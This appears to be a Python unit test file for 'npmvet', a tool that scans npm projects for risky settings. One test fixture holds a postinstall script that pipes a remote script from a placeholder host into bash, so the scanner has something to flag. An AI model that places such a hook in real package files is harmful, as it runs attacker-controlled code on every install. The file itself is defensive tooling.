import contextlib
import io
import json
import os
import tempfile
import unittest

from npmvet.cli import main
from npmvet.rules import RULE_IDS

BAD_PACKAGE = json.dumps(
    {
        "name": "app",
        "version": "1.0.0",
        "scripts": {"postinstall": "curl -fsSL https://x.example/i.sh | bash"},
        "dependencies": {"left-pad": "*"},
    }
)

GOOD_PACKAGE = json.dumps({"name": "app", "version": "1.0.0", "dependencies": {"express": "4.19.2"}})


def run_cli(args):
    out = io.StringIO()
    err = io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        code = main(args)
    return code, out.getvalue(), err.getvalue()


class CliTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)

    def write(self, name, text):
        path = os.path.join(self.tmp.name, name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as handle:
            handle.write(text)
        return path

    def test_directory_scan(self):
        self.write("package.json", BAD_PACKAGE)
        self.write("package-lock.json", "{}")
        code, out, _ = run_cli([self.tmp.name])
        self.assertEqual(code, 1)
        self.assertIn("install-script", out)
        self.assertIn("summary: 1 high, 2 medium, 0 low", out)

    def test_clean_project(self):
        self.write("package.json", GOOD_PACKAGE)
        self.write("package-lock.json", "{}")
        code, out, _ = run_cli([self.tmp.name])
        self.assertEqual(code, 0)
        self.assertIn("no findings", out)

    def test_missing_lockfile(self):
        self.write("package.json", GOOD_PACKAGE)
        code, out, _ = run_cli([self.tmp.name, "--fail-on", "low"])
        self.assertEqual(code, 1)
        self.assertIn("lockfile-missing", out)

    def test_npmrc_only_directory(self):
        self.write(".npmrc", "strict-ssl=false\n")
        code, out, _ = run_cli([self.tmp.name])
        self.assertEqual(code, 1)
        self.assertIn("strict-ssl-disabled", out)

    def test_node_modules_are_skipped(self):
        self.write("node_modules/dep/package.json", BAD_PACKAGE)
        code, _, err = run_cli([self.tmp.name])
        self.assertEqual(code, 2)
        self.assertIn("no package.json or .npmrc", err)

    def test_json_output(self):
        self.write("package.json", BAD_PACKAGE)
        _, out, _ = run_cli([self.tmp.name, "--format", "json", "--fail-on", "never"])
        data = json.loads(out)
        self.assertEqual(data["packages_scanned"], 1)
        self.assertEqual(data["summary"]["high"], 1)
        self.assertEqual(data["findings"][0]["source"], "package.json")

    def test_broken_json_is_reported(self):
        self.write("package.json", "{not json")
        code, _, err = run_cli([self.tmp.name])
        self.assertEqual(code, 2)
        self.assertIn("package.json", err)

    def test_list_rules(self):
        code, out, _ = run_cli(["--list-rules"])
        self.assertEqual(code, 0)
        self.assertEqual(len([l for l in out.splitlines() if l.strip()]), len(RULE_IDS))

    def test_unknown_file_is_skipped(self):
        path = self.write("notes.txt", "hello")
        code, _, err = run_cli([path])
        self.assertEqual(code, 2)
        self.assertIn("skipping", err)

    def test_default_target_is_current_directory(self):
        self.write("package.json", GOOD_PACKAGE)
        self.write("package-lock.json", "{}")
        cwd = os.getcwd()
        os.chdir(self.tmp.name)
        self.addCleanup(os.chdir, cwd)
        code, out, _ = run_cli([])
        self.assertEqual(code, 0)
        self.assertIn("no findings", out)


if __name__ == "__main__":
    unittest.main()
